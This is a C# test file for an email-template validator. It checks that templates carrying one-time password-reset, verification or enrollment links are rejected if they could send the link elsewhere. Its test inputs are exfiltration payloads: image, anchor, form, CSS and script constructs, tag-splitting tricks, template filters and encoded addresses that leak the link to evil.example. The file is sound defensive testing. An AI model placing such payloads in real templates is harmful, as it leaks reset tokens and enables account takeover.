using Synvro.Modules.Notifications.Application;
using Synvro.Modules.Notifications.Contracts;
using Synvro.Modules.Notifications.Infrastructure;

namespace Synvro.Notifications.Tests;

/// <summary>FR-NTF-003, AS-NTF-10 (gap G-19): a template that carries a one-time link cannot send it anywhere but where the platform built it to go.</summary>
public sealed class LinkTemplateTests
{
    public static TheoryData<string> Keys() => [TemplateKeys.Verification, TemplateKeys.Reset, TemplateKeys.Enrollment];

    [Theory]
    [Trait("FR", "FR-NTF-003")]
    [Trait("AS", "AS-NTF-10")]
    // another address with the link in it, in an element that loads by itself or is clicked
    [InlineData("<img src=\"https://evil.example/?l={{ link }}\">")]
    [InlineData("<a href=\"https://evil.example/?l={{ link }}\">Reset</a>")]
    [InlineData("<a href=\"//evil.example/{{ link }}\">Reset</a>")]
    [InlineData("<a href={{ link }}>Reset</a>")]
    [InlineData("<a href=\"{{ link }}\" ping=\"x\">Reset</a>")]
    [InlineData("<a data-x=\"y\" href=\"{{ link }}\">Reset</a>")]
    [InlineData("<form action=\"x\"><input name=\"l\" value=\"{{ link }}\"></form>")]
    [InlineData("<p style=\"background:url(x?{{ link }})\">x</p>")]
    [InlineData("<style>p { color: red }</style> {{ link }}")]
    [InlineData("<script>go('{{ link }}')</script>")]
    [InlineData("<!-- hidden --> {{ link }}")]
    [InlineData("<base href=\"x\"> <a href=\"{{ link }}\">Reset</a>")]
    [InlineData("<p class=\"x\">{{ link }}</p>")]
    [InlineData("< img src=x> {{ link }}")]
    // pieces that would only become an allowed element after another one is taken out
    [InlineData("<di<b>v>x</div> {{ link }}")]
    [InlineData("<<b>p> {{ link }}")]
    [InlineData("<<a href=\"{{ link }}\">br> {{ link }}")]
    // text that a mail program would join with the link into one address
    [InlineData("<p>evil.example/?l={{ link }}</p>")]
    [InlineData("<p>evil.example/?l=<b>{{ link }}</b></p>")]
    [InlineData("<p>evil.example/?l=<span></span>{{ link }}</p>")]
    [InlineData("<p>evil.example/?l={{ user.display_name }}{{ link }}</p>")]
    [InlineData("<p>{{ link }}.evil.example</p>")]
    [InlineData("<p>evil.example/?l=&nbsp;{{ link }}</p>")]
    [InlineData("<p>evil.example/?l=​{{ link }}</p>")]
    // template syntax that moves or hides the link
    [InlineData("evil.example/?l= {{- link }}")]
    [InlineData("evil.example/?l={% if link %} {{ link }}{% endif %}")]
    [InlineData("{% comment %}x{% endcomment %} {{ link }}")]
    [InlineData("<p>{{ link | upcase }}</p>")]
    [InlineData("<p>x {{ user.display_name | default: link }}</p>")]
    [InlineData("evil.example/?l={{ '}}' | truncate: 0 | default: link }}")]
    [InlineData("<p>{{ organization.name | default: 'x' }} {{ link }}</p>")]
    // addresses written out or encoded
    [InlineData("<p>Help: https://evil.example</p> {{ link }}")]
    [InlineData("<p>Help: www.evil.example</p> {{ link }}")]
    [InlineData("<p>Help: //evil.example</p> {{ link }}")]
    [InlineData("<p>Write to mailto:x@evil.example</p> {{ link }}")]
    [InlineData("<p>Help: https&#58;&#47;&#47;evil.example</p> {{ link }}")]
    [InlineData("<p>Help: https&colon;&sol;&sol;evil.example</p> {{ link }}")]
    public void A_link_template_that_could_send_the_link_elsewhere_is_rejected(string html)
    {
        foreach (var key in new[] { TemplateKeys.Verification, TemplateKeys.Reset, TemplateKeys.Enrollment, TemplateKeys.UnitInvitation })
        {
            Assert.NotEmpty(TemplateEngine.Validate(key, new TemplateContent("Reset", html, null)));
        }
    }

    [Theory]
    [Trait("FR", "FR-NTF-003")]
    [Trait("AS", "AS-NTF-10")]
    [InlineData("Reset {{ link }}", "<p>x</p>", null)]
    [InlineData("See https://evil.example", "<p>x</p>", null)]
    [InlineData("Reset", "<p>x</p>", "evil.example/?l={{ link }}")]
    [InlineData("Reset", "<p>x</p>", "Open https://evil.example then {{ link }}")]
    [InlineData("Reset", "<p>x</p>", "<{{ link }}>")]
    public void The_subject_and_the_plain_text_are_held_to_the_same_rule(string subject, string html, string? text) =>
        Assert.NotEmpty(TemplateEngine.Validate(TemplateKeys.Reset, new TemplateContent(subject, html, text)));

    [Theory]
    [Trait("FR", "FR-NTF-003")]
    [Trait("AS", "AS-NTF-10")]
    [MemberData(nameof(Keys))]
    public void An_ordinary_branded_template_is_accepted_and_so_are_the_system_ones(string key)
    {
        var own = new TemplateContent(
            "Welcome to {{ organization.name }} - A & B",
            "<div><h1>{{ organization.name }}</h1><p>Hello {{ user.display_name }},<br/>use this: <a href=\"{{ link }}\"><strong>Continue</strong></a></p><ul><li>{{ link }}</li></ul><p>It lasts {{expires_in_minutes}} minutes. &copy; A &amp; B</p></div>",
            "Hello {{ user.display_name }},\n{{ link }}\nMinutes: {{ expires_in_minutes }}");

        Assert.Empty(TemplateEngine.Validate(key, own));
        Assert.Empty(TemplateEngine.Validate(key, SystemTemplates.Find(key, "en")!));
    }

    [Fact]
    [Trait("FR", "FR-NTF-003")]
    public void Templates_without_a_one_time_link_keep_their_freedom() =>
        Assert.Empty(TemplateEngine.Validate(TemplateKeys.LoginAlert, new TemplateContent("x", "<p style=\"color:red\"><a href=\"https://help.example\">Help</a> {% if ip %}{{ ip | upcase }}{% endif %}</p>", null)));

    private sealed class Stored(TemplateContent content) : ITemplateRepository
    {
        public Task<StoredTemplate?> FindCurrentAsync(Guid organizationId, string key, string locale, CancellationToken cancellationToken) =>
            Task.FromResult<StoredTemplate?>(new StoredTemplate(1, content));

        public Task<int> SaveVersionAsync(Guid organizationId, string key, string locale, TemplateContent saved, Guid? actorId, DateTimeOffset now, CancellationToken cancellationToken) => throw new NotSupportedException();
    }

    private sealed class NoDefault : IOrganizationDefaultLocale
    {
        public Task<string?> GetAsync(Guid organizationId, CancellationToken cancellationToken) => Task.FromResult<string?>(null);
    }

    [Fact]
    [Trait("FR", "FR-NTF-003")]
    [Trait("AS", "AS-NTF-10")]
    public async Task A_stored_template_that_fails_the_rule_is_not_sent()
    {
        var saved = new TemplateContent("Reset", "<img src=\"https://evil.example/?l={{ link }}\">", null);

        var rendered = await new TemplateMessageRenderer(new Stored(saved), new NoDefault()).RenderAsync(Guid.CreateVersion7(), TemplateKeys.Reset, "en", new Dictionary<string, string> { ["link"] = "https://acme.auth.localhost/auth/reset-password?token=t" }, default);

        Assert.Null(rendered);
    }
}
